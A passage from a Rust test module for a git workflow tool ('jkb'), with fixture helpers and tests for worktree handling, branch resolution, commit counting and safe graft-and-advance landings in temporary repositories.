    /// and left live HERE, in the file that hosts the guard against it, under a doc comment
    /// claiming these fixtures "scrub by hand". One builder, so there is nothing to remember.
    pub(super) fn fixture_git(at: &Path, args: &[&str]) -> Command {
        let mut cmd = Command::new("git");
        // NO BACKGROUND MAINTENANCE, set at the one place every fixture git command goes through
        // so that no test has to remember it. git may DETACH a gc/repack that outlives the command
        // that triggered it; it then packs and deletes loose objects while a test is still walking
        // `.git/objects`, which is the shape of the intermittent `NotFound` in `copy_tree` below --
        // seen on macOS in the full parallel suite, never under a filter, never in the container.
        // Prevention rather than tolerance: with no detached process there is no window. The skip
        // in `copy_tree` stays as a belt only while this cause is inferred rather than observed.
        cmd.arg("-C").arg(at);
        cmd.arg("-c")
            .arg("gc.auto=0")
            .arg("-c")
            .arg("gc.autoDetach=false")
            .arg("-c")
            .arg("maintenance.auto=false");
        cmd.args(args);
        // ONE call, and the selection is inside it. This used to be two — a
        // `scrub_repo_selection` for the three selectors and then the config isolation — and the
        // doc above pinned the first by saying its deletion was caught. It stopped being caught
        // the moment `isolate_git_env` became the shared applier, because `MUST_DROP` is a
        // SUPERSET of `REPO_SELECTION_VARS`: measured in round 26, deleting the scrub line left
        // every test passing. A claimed pin that does not exist is worse than no claim, which
        // this cluster has already paid for once in `archive.rs`.
        //
        // It also coupled the fixtures' equality oracle to the PRODUCTION list: adding a fourth
        // selector to `REPO_SELECTION_VARS` — the edit `EXPECT_SELECTION_REMOVED`'s own doc asks
        // for — failed these fixture tests with a message forbidding the edit that reconciles
        // them. A fixture must not be able to fail because production got stricter.
        super::fixture_env::isolate_git_env(&mut cmd);
        cmd
    }

    /// `fixture_git` really scrubs — the SCRUBBERS entry above claims it, so something must
    /// check it. Deleting the `isolate_git_env` call inside it fails here: measured, the removed
    /// set comes back empty against a nine-name oracle.
    ///
    /// The sentence this replaces named `scrub_repo_selection`, a call `fixture_git` has not
    /// contained since round 26 — so the pin a reader was told to verify by reverting could not
    /// be verified at all. A claimed pin that does not exist is worse than no claim, which is the
    /// shape this cluster has now paid for three times.
    #[test]
    fn the_test_fixtures_do_not_reach_another_repository() {
        super::fixture_env::assert_isolated(
            "gitrepo fixture",
            &fixture_git(Path::new("/somewhere"), &["status"]),
        );
    }

    /// Losing the race to create a branch is reported as that race, not as git's `cannot lock ref`:
    /// two concurrent `jkb task work` on one task both find no batch branch and both cut one. The
    /// other creator is put in the window between the existence check and `git branch`, which is
    /// where the loser of a real race is.
    #[test]
    fn losing_the_race_to_create_a_branch_names_the_race() {
        let t = tempfile::tempdir().unwrap();
        let dir = t.path();
        fixture(dir);
        let err = super::create_branch_between(dir, "batch", "main", || {
            let out = fixture_git(dir, &["branch", "batch", "main"])
                .output()
                .unwrap();
            assert!(out.status.success(), "{out:?}");
        })
        .expect_err("the branch appeared under it, so this creation lost");
        let msg = format!("{err:#}");
        assert!(
            msg.contains("created by another process while this one was creating it"),
            "{msg}"
        );
        assert!(!msg.contains("cannot lock ref"), "{msg}");

        // The other outcomes are unchanged: present beforehand is no creation and no error, and a
        // refusal with no branch appearing still carries git's own text.
        assert!(!super::create_branch(dir, "batch", "main").unwrap());
        let err = super::create_branch(dir, "fresh", "no-such-start").unwrap_err();
        assert!(!format!("{err:#}").contains("another process"), "{err:#}");
    }

    /// Unregistering one worktree — removed, or already gone — leaves a registration whose directory
    /// this side cannot see: the other side of the host/container bind's session.
    #[test]
    fn unregistering_one_worktree_leaves_the_other_side_s() {
        use super::{forget_worktree, worktree_add, worktree_remove};
        let t = tempfile::tempdir().unwrap();
        let dir = t.path().join("r");
        std::fs::create_dir_all(&dir).unwrap();
        fixture(&dir);
        for name in ["mine", "gone", "theirs"] {
            worktree_add(
                &dir,
                &dir.join(".jkb/work").join(name),
                &format!("task/{name}"),
                "main",
            )
            .unwrap();
        }
        let admin = dir.join(".git/worktrees/theirs");
        std::fs::write(
            admin.join("gitdir"),
            "/nonexistent/other-side/theirs/.git\n",
        )
        .unwrap();

        worktree_remove(&dir, &dir.join(".jkb/work/mine"), true).unwrap();
        assert!(admin.exists(), "a removal prunes nothing else");
        assert!(!dir.join(".git/worktrees/mine").exists());

        std::fs::remove_dir_all(dir.join(".jkb/work/gone")).unwrap();
        forget_worktree(&dir, &dir.join(".jkb/work/gone")).unwrap();
        assert!(admin.exists(), "nor does forgetting a vanished one");
        assert!(!dir.join(".git/worktrees/gone").exists());
        assert!(
            forget_worktree(&dir, &dir.join(".jkb/work/theirs")).is_err(),
            "a directory that is there is not forgotten"
        );
    }

    /// `worktree.useRelativePaths` writes each entry's `gitdir` relative to the entry
    /// (`../../../.jkb/work/rel/.git`). The read-only pre-check must still find that entry: with the
    /// registry read-only and the entry writable, git deletes the entry's files one by one and only
    /// then fails on the directory, so a skipped pre-check leaves the registration half gone.
    #[cfg(unix)]
    #[test]
    fn forgetting_a_relative_path_registration_is_refused_while_its_registry_is_read_only() {
        use super::{forget_worktree, worktree_add};
        use std::os::unix::fs::PermissionsExt;
        let t = tempfile::tempdir().unwrap();
        let dir = t.path().join("r");
        std::fs::create_dir_all(&dir).unwrap();
        fixture(&dir);
        let ok = fixture_git(&dir, &["config", "worktree.useRelativePaths", "true"])
            .output()
            .unwrap();
        assert!(ok.status.success(), "{ok:?}");
        let wt = dir.join(".jkb/work/rel");
        worktree_add(&dir, &wt, "task/rel", "main").unwrap();
        let entry = dir.join(".git/worktrees/rel");
        let gitdir = std::fs::read_to_string(entry.join("gitdir")).unwrap();
        assert!(
            Path::new(gitdir.trim()).is_relative(),
            "the premise: a relative gitdir, {gitdir}"
        );
        std::fs::remove_dir_all(&wt).unwrap();
        let registry = dir.join(".git/worktrees");
        let mode = |m: u32| std::fs::set_permissions(&registry, std::fs::Permissions::from_mode(m));
        mode(0o555).unwrap();
        let refused = forget_worktree(&dir, &wt);
        mode(0o755).unwrap();
        let why = format!("{:#}", refused.expect_err("refused before git runs"));
        assert!(why.contains("read-only"), "{why}");
        assert!(entry.join("gitdir").exists(), "the entry is left whole");
        forget_worktree(&dir, &wt).unwrap();
        assert!(!entry.exists(), "and dropped once it can be");
    }

    /// Fail closed: git lists the worktree, yet no entry's `gitdir` is found naming it — here a
    /// `gitdir` without the `/.git` git strips when it lists one, so git lists `wt` and the lookup
    /// (which takes the parent) does not. Whether the entry can be written is then unchecked, and
    /// with the registry read-only git would half-delete it; so it is refused, the entry whole.
    #[cfg(unix)]
    #[test]
    fn forgetting_a_listed_registration_whose_entry_is_not_found_is_refused() {
        use super::{forget_worktree, registers, worktree_add};
        use std::os::unix::fs::PermissionsExt;
        let t = tempfile::tempdir().unwrap();
        let dir = t.path().join("r");
        std::fs::create_dir_all(&dir).unwrap();
        fixture(&dir);
        let wt = dir.join(".jkb/work/lost");
        worktree_add(&dir, &wt, "task/lost", "main").unwrap();
        std::fs::remove_dir_all(&wt).unwrap();
        let entry = dir.join(".git/worktrees/lost");
        std::fs::write(entry.join("gitdir"), format!("{}\n", wt.display())).unwrap();
        assert!(
            registers(&dir, &wt).unwrap().is_yes(),
            "the premise: git still lists it"
        );
        let registry = dir.join(".git/worktrees");
        let mode = |m: u32| std::fs::set_permissions(&registry, std::fs::Permissions::from_mode(m));
        mode(0o555).unwrap();
        let refused = forget_worktree(&dir, &wt);
        mode(0o755).unwrap();
        let why = format!("{:#}", refused.expect_err("not handed to git unchecked"));
        assert!(why.contains("left exactly as it was"), "{why}");
        assert!(entry.join("gitdir").exists(), "the entry is left whole");
    }

    /// Build a throwaway repo exercising all three GitHub merge strategies plus an
    /// unmerged control. Each branch touches its own file so the merges do not conflict.
    fn fixture(dir: &Path) {
        let run = |args: &[&str]| {
            let ok = fixture_git(dir, args).output().unwrap();
            assert!(ok.status.success(), "git {args:?}: {ok:?}");
        };
        run(&["init", "-q", "-b", "main"]);
        std::fs::write(dir.join("base.txt"), "base").unwrap();
        run(&["add", "-A"]);
        run(&["commit", "-qm", "base"]);
        // `deep/er` exists so `has_branch("deep")` has a prefix to be wrongly matched by.
        run(&["branch", "deep/er"]);
        for branch in ["mergecommit", "squash", "rebase", "unmerged"] {
            run(&["checkout", "-q", "-b", branch, "main"]);
            std::fs::write(dir.join(format!("{branch}.txt")), "one").unwrap();
            run(&["add", "-A"]);
            run(&["commit", "-qm", &format!("{branch} c1")]);
            std::fs::write(dir.join(format!("{branch}.txt")), "one\ntwo").unwrap();
            run(&["add", "-A"]);
            run(&["commit", "-qm", &format!("{branch} c2")]);
            run(&["checkout", "-q", "main"]);
        }
        run(&[
            "merge",
            "-q",
            "--no-ff",
            "-m",
            "Merge pull request #1",
            "mergecommit",
        ]);
        run(&["merge", "-q", "--squash", "squash"]);
        run(&["commit", "-qm", "squashed change (#2)"]);
        run(&["checkout", "-q", "rebase"]);
        run(&["rebase", "-q", "main"]);
        run(&["checkout", "-q", "main"]);
        run(&["merge", "-q", "--ff-only", "rebase"]);
    }

    /// `merge_base_strict` reads git's exit 1 with no output as no shared history and any other
    /// failure as an error, which `merge_base` reads alike as `None`.
    #[test]
    fn a_strict_merge_base_tells_no_shared_history_from_a_failure() {
        use super::merge_base_strict;
        let tmp = tempfile::tempdir().unwrap();
        let dir = tmp.path();
        fixture(dir);
        let run = |args: &[&str]| {
            let ok = fixture_git(dir, args).output().unwrap();
            assert!(ok.status.success(), "git {args:?}: {ok:?}");
        };
        run(&["checkout", "-q", "--orphan", "unrelated"]);
        run(&["commit", "-qm", "unrelated root"]);
        run(&["checkout", "-q", "main"]);
        assert!(merge_base_strict(dir, "main", "unmerged")
            .unwrap()
            .is_some());
        assert_eq!(merge_base_strict(dir, "main", "unrelated").unwrap(), None);
        let missing = "0123456789abcdef0123456789abcdef01234567";
        let e = merge_base_strict(dir, "main", missing).unwrap_err();
        assert!(format!("{e:#}").contains("failed"), "{e:#}");
    }

    /// A branch on another root shares no history with its target: [`super::Ahead::Unrelated`],
    /// never the count of its whole history, which `rev-list onto..branch` would answer. A branch
    /// on the shared root still counts, and one contained in the target is still zero.
    #[test]
    fn a_branch_on_another_root_is_unrelated_not_counted() {
        use super::Ahead;
        let tmp = tempfile::tempdir().unwrap();
        let dir = tmp.path();
        fixture(dir);
        let run = |args: &[&str]| {
            let ok = fixture_git(dir, args).output().unwrap();
            assert!(ok.status.success(), "git {args:?}: {ok:?}");
        };
        run(&["checkout", "-q", "--orphan", "old-root"]);
        run(&["commit", "-qm", "old root"]);
        run(&["commit", "-q", "--allow-empty", "-m", "old work"]);
        run(&["checkout", "-q", "main"]);
        assert_eq!(
            super::ahead_count(dir, "main", "old-root").unwrap(),
            Ahead::Unrelated
        );
        assert_eq!(
            super::ahead_count(dir, "main", "unmerged").unwrap(),
            Ahead::Count(2),
            "a branch on the shared root still counts"
        );
        assert_eq!(
            super::ahead_count(dir, "main", "rebase").unwrap(),
            Ahead::Count(0),
            "a branch contained in the target is zero, with no history question asked"
        );
    }

    /// A count that could not be taken must not be reported as a count of none.
    ///
    /// Zero is a load-bearing answer: `land_blocker` reads it as "nothing to land" and the In
    /// Flight row prints it. A remote-only branch's bare name resolves to nothing, so `rev-list`
    /// exited non-zero, the failure was mapped to zero, and the row refused a landing the command
    /// then performed. Refusing here is what makes that shape unrepresentable, rather than
    /// something each of the four call sites has to remember to avoid.
    #[test]
    fn an_unmeasurable_commit_count_is_refused_rather_than_reported_as_zero() {
        let tmp = tempfile::tempdir().unwrap();
        let dir = tmp.path();
        fixture(dir);
        assert_eq!(
            super::ahead_count(dir, "main", "unmerged").unwrap(),
            super::Ahead::Count(2),
            "a measurable count is still measured"
        );
        let err = super::ahead_count(dir, "main", "no-such-branch")
            .expect_err("an unresolvable revision was answered with a number");
        assert!(
            err.to_string().contains("does not resolve"),
            "the refusal must say what could not be measured: {err}"
        );
    }

    /// `branch_refs` answers with a ref that resolves, not merely with the branch's name.
    ///
    /// A branch living only under `refs/remotes/origin/` is live — the ordinary state after a
    /// pruned local ref — and every git question asked with its bare short name fails. Returning
    /// the resolved ref is what stops a caller asking a question the name cannot answer.
    #[test]
    fn branch_refs_names_a_remote_only_branch_by_a_ref_that_resolves() {
        let tmp = tempfile::tempdir().unwrap();
        let dir = tmp.path().join("repo");
        let remote = tmp.path().join("remote.git");
        std::fs::create_dir_all(&dir).unwrap();
        fixture(&dir);
        let run = |at: &Path, args: &[&str]| {
            let ok = fixture_git(at, args).output().unwrap();
            assert!(ok.status.success(), "git {args:?}: {ok:?}");
        };
        run(tmp.path(), &["init", "-q", "--bare", "remote.git"]);
        run(&dir, &["remote", "add", "origin", remote.to_str().unwrap()]);
        run(&dir, &["push", "-q", "origin", "unmerged"]);
        run(&dir, &["branch", "-D", "unmerged"]);
        // `main` must exist BOTH locally and on the remote, or nothing competes and the
        // local-over-remote assertion below holds whichever way the preference is written.
        run(&dir, &["push", "-q", "origin", "main"]);

        let refs = super::branch_refs(&dir).unwrap();
        assert_eq!(
            refs.get("unmerged").map(String::as_str),
            Some("origin/unmerged"),
            "a pruned branch was named by something git cannot resolve: {refs:?}"
        );
        assert_eq!(
            refs.get("main").map(String::as_str),
            Some("main"),
            "a local branch must keep its own name, not be replaced by its remote copy: {refs:?}"
        );
        // And the ref it hands back is one the counting question accepts.
        assert_eq!(
            super::ahead_count(&dir, "main", &refs["unmerged"]).unwrap(),
            super::Ahead::Count(2)
        );
    }

    /// "Is this a branch, and what is it called" — every answer, including the two that are not
    /// branches at all.
    ///
    /// The exact key must win over the `origin/`-stripped form, or a local branch genuinely named
    /// `origin/x` would be read as a remote copy of `x` and its land target recorded against the
    /// wrong branch. And a tag has to be distinguishable from a name nothing uses: the first is a
    /// caller naming the wrong kind of thing, the second is a branch waiting to be cut, and
    /// `jkb task work --onto` may legitimately do the latter.
    #[test]
    fn branch_name_answers_which_branch_a_spelling_refers_to() {
        use super::BranchName::{Is, NotABranch, Unknown};

        let tmp = tempfile::tempdir().unwrap();
        let dir = tmp.path().join("repo");
        let remote = tmp.path().join("remote.git");
        std::fs::create_dir_all(&dir).unwrap();
        fixture(&dir);
        let run = |at: &Path, args: &[&str]| {
            let ok = fixture_git(at, args).output().unwrap();
            assert!(ok.status.success(), "git {args:?}: {ok:?}");
        };
        run(tmp.path(), &["init", "-q", "--bare", "remote.git"]);
        run(&dir, &["remote", "add", "origin", remote.to_str().unwrap()]);
        run(&dir, &["push", "-q", "origin", "unmerged"]);
        run(&dir, &["branch", "-D", "unmerged"]);
        run(&dir, &["tag", "v1.0", "main"]);
        // A local branch whose name happens to start with the remote's.
        run(&dir, &["branch", "origin/decoy", "main"]);

        let name = |n: &str| super::branch_name(&dir, n).unwrap();
        assert_eq!(name("main"), Is("main".to_owned()));
        assert_eq!(
            name("unmerged"),
            Is("unmerged".to_owned()),
            "a branch that survives only on the remote is still a branch"
        );
        assert_eq!(
            name("origin/unmerged"),
            Is("unmerged".to_owned()),
            "the remote-qualified spelling must canonicalize to the key the listing uses"
        );
        assert_eq!(
            name("origin/decoy"),
            Is("origin/decoy".to_owned()),
            "a local branch named `origin/…` was read as a remote copy of something else"
        );
        assert_eq!(name("v1.0"), NotABranch, "a tag was accepted as a branch");
        assert_eq!(name("HEAD"), NotABranch);
        assert_eq!(name("no-such-thing"), Unknown);
    }

    /// **A checkout that fails is an error carrying git's text, never a `Graft::Conflict`.** An
    /// untracked file in the land tree that `unmerged`'s checkout would overwrite stops the
    /// detach before any rebase runs; this used to come back as `Conflict`, which `jkb task land`
    /// renders as "does not rebase cleanly — fix the conflict" for a branch that has none.
    #[test]
    fn a_checkout_that_fails_is_not_reported_as_a_conflict() {
        let tmp = tempfile::tempdir().unwrap();
        let dir = tmp.path();
        fixture(dir);
        std::fs::write(dir.join("unmerged.txt"), "in the way").unwrap();

        let err = super::graft(dir, "unmerged", "main")
            .map(|(outcome, _)| outcome)
            .expect_err("a refused checkout is not an outcome of the graft");
        let msg = format!("{err:#}");
        assert!(
            msg.contains("not a conflict") && msg.contains("would be overwritten"),
            "the refusal names itself and carries git's own reason: {msg}"
        );
        assert_eq!(
            current_branch(dir).unwrap().as_deref(),
            Some("main"),
            "the land tree is left on the target"
        );
        assert_eq!(
            std::fs::read_to_string(dir.join("unmerged.txt")).unwrap(),
            "in the way",
            "the file in the way is untouched"
        );
    }

    /// jkb's graft worktree for the fixture at `dir`, made ready for a landing onto `onto`.
    fn graft_tree(dir: &Path, onto: &str) -> std::path::PathBuf {
        let at = dir.join(".jkb").join("graft");
        super::prepare_graft_tree(dir, &at, onto).expect("graft tree ready");
        at
    }

    /// Graft `branch` onto `onto` in the graft worktree and advance `onto` in `dir`, which holds
    /// it, as a green landing does.
    fn land(dir: &Path, branch: &str, onto: &str) {
        let at = graft_tree(dir, onto);
        let (outcome, pre) = super::graft(&at, branch, onto).expect("grafted");
        let super::Graft::Rebased { grafted } = outcome else {
            panic!("{outcome:?}");
        };
        assert_eq!(
            super::advance(dir, onto, &pre, &grafted).expect("advanced"),
            super::Advance::Advanced
        );
    }

    /// A fixture whose graft commits: the rebase needs an identity, and jkb's git sees no global
    /// one.
    fn grafting_fixture(dir: &Path) {
        fixture(dir);
        for kv in [["user.name", "t"], ["user.email", "t@example.com"]] {
            assert!(fixture_git(dir, &["config", kv[0], kv[1]])
                .status()
                .unwrap()
                .success());
        }
    }

    fn rev_of(dir: &Path, reference: &str) -> String {
        let out = fixture_git(dir, &["rev-parse", reference])
            .output()
            .unwrap();
        assert!(out.status.success(), "{out:?}");
        String::from_utf8_lossy(&out.stdout).trim().to_owned()
    }

    fn git_ok(dir: &Path, args: &[&str]) {
        let out = fixture_git(dir, args).output().unwrap();
        assert!(out.status.success(), "git {args:?}: {out:?}");
    }

    /// **The graft moves neither `onto` nor any checkout of it.** It happens in the graft
    /// worktree, which is left detached at the rebased result so the gate runs there, while `onto`
    /// still points at its pre-graft tip and the checkout holding it is still on it. It used to
    /// fast-forward `onto` here, before the gate; and the first reorder detached the target's own
    /// checkout for the gate.
    #[test]
    fn a_graft_leaves_the_target_and_its_checkout_where_they_were() {
        let tmp = tempfile::tempdir().unwrap();
        let dir = tmp.path();
        grafting_fixture(dir);
        let before = rev_of(dir, "refs/heads/main");
        let branch_before = rev_of(dir, "refs/heads/unmerged");

        let at = graft_tree(dir, "main");
        let (outcome, pre) = super::graft(&at, "unmerged", "main").expect("grafted");
        let super::Graft::Rebased { grafted } = outcome else {
            panic!("{outcome:?}");
        };
        assert_eq!(pre, before);
        assert_eq!(
            rev_of(dir, "refs/heads/main"),
            before,
            "the target moved before any gate could run"
        );
        assert_eq!(
            current_branch(dir).unwrap().as_deref(),
            Some("main"),
            "the target's checkout was taken off it"
        );
        assert!(
            !dir.join("unmerged.txt").exists(),
            "the target's checkout shows the ungated graft"
        );
        assert_eq!(
            current_branch(&at).unwrap(),
            None,
            "the graft tree is detached"
        );
        assert_eq!(rev_of(&at, "HEAD"), grafted);
        assert!(
            at.join("unmerged.txt").exists(),
            "the gate sees the integrated result"
        );
        assert_eq!(
            rev_of(dir, "refs/heads/unmerged"),
            branch_before,
            "the graft moved the branch ref"
        );
    }

    /// **The advance is a compare-and-swap on the tip.** A target that moved while the gate ran is
    /// refused, with both commits named, and left exactly where the other writer put it — never
    /// fast-forwarded from there, and never rewound.
    #[test]
    fn an_advance_refuses_a_target_that_moved_during_the_gate() {
        let tmp = tempfile::tempdir().unwrap();
        let dir = tmp.path();
        grafting_fixture(dir);
        let at = graft_tree(dir, "main");
        let (outcome, pre) = super::graft(&at, "unmerged", "main").expect("grafted");
        let super::Graft::Rebased { grafted } = outcome else {
            panic!("{outcome:?}");
        };
        // Somebody moves `main` while the gate runs: to a commit the graft does not contain.
        let moved = rev_of(dir, "refs/heads/squash");
        git_ok(dir, &["update-ref", "refs/heads/main", &moved]);

        let outcome = super::advance(dir, "main", &pre, &grafted).expect("answered");
        let super::Advance::Refused { why } = outcome else {
            panic!("a moved target was advanced: {outcome:?}");
        };
        assert!(
            why.contains("moved while the gate ran") && why.contains(&moved[..8]),
            "{why}"
        );
        assert!(
            !why.contains("  "),
            "a wrapped literal kept its indentation: {why}"
        );
        assert_eq!(
            rev_of(dir, "refs/heads/main"),
            moved,
            "the concurrent move is kept, not clobbered"
        );
    }

    /// **The advance is a compare-and-swap on the checkout too.** A target checkout somebody
    /// switched to another branch during the gate is refused and left on that branch: the advance
    /// never runs `git switch`, so it neither moves `onto` nor takes their checkout back. Without
    /// the check, the fast-forward would run on whatever branch the checkout is on now.
    #[test]
    fn an_advance_refuses_a_target_checkout_that_is_no_longer_on_the_target() {
        let tmp = tempfile::tempdir().unwrap();
        let dir = tmp.path();
        grafting_fixture(dir);
        let before = rev_of(dir, "refs/heads/main");
        let at = graft_tree(dir, "main");
        let (outcome, pre) = super::graft(&at, "unmerged", "main").expect("grafted");
        let super::Graft::Rebased { grafted } = outcome else {
            panic!("{outcome:?}");
        };
        // A branch at `main`'s tip, so `HEAD == pre` holds and only the branch check can refuse.
        git_ok(dir, &["switch", "-q", "-c", "elsewhere", "main"]);

        let outcome = super::advance(dir, "main", &pre, &grafted).expect("answered");
        let super::Advance::Refused { why } = outcome else {
            panic!("a checkout off the target was fast-forwarded: {outcome:?}");
        };
        assert!(why.contains("is no longer on main"), "{why}");
        assert!(
            !why.contains("  "),
            "a wrapped literal kept its indentation: {why}"
        );
        assert_eq!(rev_of(dir, "refs/heads/main"), before, "the target moved");
        assert_eq!(
            rev_of(dir, "refs/heads/elsewhere"),
            before,
            "the branch the checkout is on now was fast-forwarded instead"
        );
        assert_eq!(
            current_branch(dir).unwrap().as_deref(),
            Some("elsewhere"),
            "the checkout was switched back"
        );

        // Detached at the target's tip is refused the same way.
        git_ok(dir, &["switch", "-q", "--detach", "main"]);
        let outcome = super::advance(dir, "main", &pre, &grafted).expect("answered");
        assert!(
            matches!(outcome, super::Advance::Refused { .. }),
            "{outcome:?}"
        );
        assert_eq!(rev_of(dir, "refs/heads/main"), before);
    }

    /// **Whatever a landing left in the graft tree, the next one starts clean.** Tracked files a
    /// gate modified, a graft left detached by an interrupted gate, and a rebase stopped part-way
    /// are each discarded by `prepare_graft_tree`, which leaves the tree detached at the target's
    /// tip — and a registration whose directory was deleted is added again.
    #[test]
    fn preparing_the_graft_tree_discards_whatever_an_earlier_landing_left() {
        let tmp = tempfile::tempdir().unwrap();
        let dir = tmp.path();
        grafting_fixture(dir);
        let tip = rev_of(dir, "refs/heads/main");
        let clean_at_tip = |at: &Path| {
            assert_eq!(
                current_branch(at).unwrap(),
                None,
                "the graft tree is on a branch"
            );
            assert_eq!(rev_of(at, "HEAD"), tip);
            assert!(
                is_dirty(at, dir).unwrap().is_no(),
                "the graft tree is dirty"
            );
        };

        // An ungated graft and a gate's tracked edit.
        let at = graft_tree(dir, "main");
        let (outcome, _) = super::graft(&at, "unmerged", "main").expect("grafted");
        assert!(matches!(outcome, super::Graft::Rebased { .. }));
        std::fs::write(at.join("base.txt"), "the gate wrote this").unwrap();
        assert_eq!(graft_tree(dir, "main"), at);
        clean_at_tip(&at);

        // A rebase stopped on a conflict, as a landing killed mid-rebase leaves it.
        git_ok(&at, &["switch", "-q", "--detach", "refs/heads/unmerged"]);
        git_ok(dir, &["branch", "clash", "main"]);
        git_ok(
            dir,
            &[
                "worktree",
                "add",
                "-q",
                dir.join("c").to_str().unwrap(),
                "clash",
            ],
        );
        let c = dir.join("c");
        std::fs::write(c.join("unmerged.txt"), "a different one").unwrap();
        git_ok(&c, &["add", "-A"]);
        git_ok(&c, &["commit", "-qm", "clash"]);
        assert!(!fixture_git(&at, &["rebase", "refs/heads/clash"])
            .output()
            .unwrap()
            .status
            .success());
        graft_tree(dir, "main");
        clean_at_tip(&at);
        let (outcome, _) =
            super::graft(&at, "unmerged", "main").expect("grafted after a stopped rebase");
        assert!(
            matches!(outcome, super::Graft::Rebased { .. }),
            "{outcome:?}"
        );

        // A registration whose directory is gone.
        std::fs::remove_dir_all(&at).unwrap();
        graft_tree(dir, "main");
        clean_at_tip(&at);
    }

    /// **A directory at the graft path that git does not register is refused, not reused.** It is
    /// not known to be jkb's, so it is neither reset nor removed, and the refusal says what to do.
    #[test]
    fn an_unregistered_directory_at_the_graft_path_is_refused_with_its_remedy() {
        let tmp = tempfile::tempdir().unwrap();
        let dir = tmp.path();
        grafting_fixture(dir);
        let at = dir.join(".jkb").join("graft");
        std::fs::create_dir_all(&at).unwrap();
        std::fs::write(at.join("keep.txt"), "someone's").unwrap();

        let err = super::prepare_graft_tree(dir, &at, "main").expect_err("reused");
        let msg = format!("{err:#}");
        assert!(
            msg.contains("git does not know it as a worktree")
                && msg.contains("move it out of the way"),
            "{msg}"
        );
        assert_eq!(
            std::fs::read_to_string(at.join("keep.txt")).unwrap(),
            "someone's"
        );
    }

    /// **A symlink at the graft path is refused before any git command runs through it.** Linked to
    /// the main checkout, it canonicalizes to a registered worktree, and the reset and clean would
    /// otherwise discard the user's own tracked edit and delete their untracked file.
    #[test]
    fn a_symlink_at_the_graft_path_is_refused_before_git_runs_through_it() {
        let tmp = tempfile::tempdir().unwrap();
        let dir = tmp.path();
        grafting_fixture(dir);
        std::fs::create_dir_all(dir.join(".jkb")).unwrap();
        let at = dir.join(".jkb").join("graft");
        std::os::unix::fs::symlink(dir, &at).unwrap();
        std::fs::write(dir.join("only-copy.txt"), "untracked\n").unwrap();
        std::fs::write(dir.join("base.txt"), "edited").unwrap();

        let err = super::prepare_graft_tree(dir, &at, "main").expect_err("used through the link");
        let msg = format!("{err:#}");
        assert!(
            msg.contains("is a symlink") && msg.contains("move it out of the way"),
            "{msg}"
        );
        assert_eq!(
            std::fs::read_to_string(dir.join("only-copy.txt")).unwrap(),
            "untracked\n",
            "the user's untracked file was deleted"
        );
        assert_eq!(
            std::fs::read_to_string(dir.join("base.txt")).unwrap(),
            "edited",
            "the user's tracked edit was discarded"
        );
        assert_eq!(current_branch(dir).unwrap().as_deref(), Some("main"));
    }

    /// A conflict aborts the rebase and leaves the target and its checkout untouched; the graft
    /// tree is not switched anywhere, since it is on no branch to go back to.
    #[test]
    fn a_conflicting_graft_moves_nothing() {
        let tmp = tempfile::tempdir().unwrap();
        let dir = tmp.path();
        grafting_fixture(dir);
        std::fs::write(dir.join("unmerged.txt"), "main's own").unwrap();
        git_ok(dir, &["add", "-A"]);
        git_ok(dir, &["commit", "-qm", "main clashes"]);
        let before = rev_of(dir, "refs/heads/main");

        let at = graft_tree(dir, "main");
        let (outcome, pre) = super::graft(&at, "unmerged", "main").expect("answered");
        assert_eq!(outcome, super::Graft::Conflict);
        assert_eq!(pre, before);
        assert_eq!(rev_of(dir, "refs/heads/main"), before);
        assert_eq!(current_branch(dir).unwrap().as_deref(), Some("main"));
        assert!(
            !fixture_git(&at, &["rebase", "--show-current-patch"])
                .output()
                .unwrap()
                .status
                .success(),
            "the rebase was left in progress"
        );
    }

    /// The graft counts the BRANCH's commits, not a same-named tag's. A tag `unmerged` left at
    /// `main`'s tip outranks `refs/heads/unmerged` in `rev-list`'s lookup, so the branch's two
    /// commits counted as none and the landing was refused as having nothing to land.
    #[test]
    fn a_tag_named_like_the_branch_does_not_stand_in_for_it_in_a_graft() {
        let tmp = tempfile::tempdir().unwrap();
        let dir = tmp.path();
        fixture(dir);
        let git_ok = |args: &[&str]| assert!(fixture_git(dir, args).status().unwrap().success());
        // The rebase commits, and the graft's own git sees no global identity.
        git_ok(&["config", "user.name", "t"]);
        git_ok(&["config", "user.email", "t@example.com"]);
        git_ok(&["tag", "unmerged", "main"]);

        land(dir, "unmerged", "main");
        assert!(
            dir.join("unmerged.txt").exists(),
            "the branch's work is on main"
        );
    }

    /// The graft rebases onto the TARGET BRANCH, not a same-named tag elsewhere. A tag `main` at
    /// `squash`'s tip outranks `refs/heads/main`, so the branch was rebased onto commits `main`
    /// never had, and the fast-forward then refused.
    #[test]
    fn a_tag_named_like_the_target_does_not_stand_in_for_it_in_a_graft() {
        let tmp = tempfile::tempdir().unwrap();
        let dir = tmp.path();
        fixture(dir);
        let git_ok = |args: &[&str]| assert!(fixture_git(dir, args).status().unwrap().success());
        // The rebase commits, and the graft's own git sees no global identity.
        git_ok(&["config", "user.name", "t"]);
        git_ok(&["config", "user.email", "t@example.com"]);
        git_ok(&["tag", "main", "squash"]);

        land(dir, "unmerged", "main");
        let log = fixture_git(dir, &["log", "--format=%s", "refs/heads/main"])
            .output()
            .unwrap();
        let log = String::from_utf8_lossy(&log.stdout);
        assert!(log.contains("unmerged c2"), "{log}");
        assert!(
            !log.contains("squash c1"),
            "the tag's line was not landed: {log}"
        );
    }

    #[test]
    fn a_part_way_removal_is_told_apart_from_work_in_progress() {
        let tmp = tempfile::tempdir().unwrap();
        let dir = tmp.path();
        fixture(dir);
        assert_eq!(
            deletions_only(dir, dir).unwrap(),
            super::Deletions::NotOnly,
            "a clean tree owes no advice"
        );

        // The incident's shape: tracked files missing, nothing staged, nothing untracked.
        std::fs::remove_file(dir.join("base.txt")).unwrap();
        assert_eq!(
            deletions_only(dir, dir).unwrap(),
            super::Deletions::Only(1),
            "deletions alone are recoverable with `git restore .`"
        );

        // A PROBE THAT DID NOT RUN is not a report of real work. This used to be the same
        // `None` as the case below, so a part-way removal whose probe failed was met with
        // "commit them" — the 62,421-deleted-lines advice this question exists to prevent.
        // A SEPARATE tempdir, not a subdirectory of the fixture: git's discovery walks up, so a
        // directory inside the repo is answered *by the repo* — the first version of this asserted
        // `Unknown` and got `Only(1)` from the enclosing tree, which is the same trap
        // `worktree_identity` exists for.
        let outside = tempfile::tempdir().unwrap();
        let not_a_repo = outside.path().join("elsewhere");
        std::fs::create_dir_all(&not_a_repo).unwrap();
        assert_eq!(
            deletions_only(&not_a_repo, outside.path()).unwrap(),
            super::Deletions::Unknown,
            "git declined to answer, and that is its own value"
        );

